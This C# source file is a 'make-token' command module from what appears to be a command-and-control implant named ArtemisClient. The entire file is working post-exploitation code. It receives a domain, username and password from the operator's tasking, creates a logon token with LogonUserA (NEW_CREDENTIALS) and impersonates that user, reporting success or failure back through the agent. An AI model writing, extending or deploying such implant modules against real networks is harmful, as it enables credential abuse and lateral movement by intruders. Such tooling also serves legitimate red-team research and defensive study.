using System.Security.Principal;
using ArtemisClient.Common;
using ArtemisClient.Models;
using ArtemisClient.Native;

namespace ArtemisClient.Commands;

public class MakeToken : AgentCommand
{
    public override string Name => "make-token";

    public override TaskResponse Execute(AgentTask task)
    {
        string response;
        try
        {
            var userDomain = task.Arguments[0];
            var password = task.Arguments[1];

            var split = userDomain.Split('\\');
            var domain = split[0];
            var username = split[1];

            var hToken = IntPtr.Zero;

            if (Advapi.LogonUserA(username, domain, password, 
                    Advapi.LogonProvider.LOGON32_LOGON_NEW_CREDENTIALS, 
                    Advapi.LogonUserProvider.LOGON32_PROVIDER_DEFAULT, 
                    ref hToken))
            {
                if (Advapi.ImpersonateLoggedOnUser(hToken))
                {
                    var identity = new WindowsIdentity(hToken);
                    response = $"Successfully impersonated {identity.Name}";
                }
                else
                {
                    response = $"Successfully made token, but failed to impersonate";
                }
            }
            else
            {
                response = "Token creation failed";
            }
        }
        catch (Exception e)
        {
            response = "Failed to make token. Exception occurred: " + e.StackTrace;
        }

        return Responses.TaskResponse(task.Id, response);
    }
}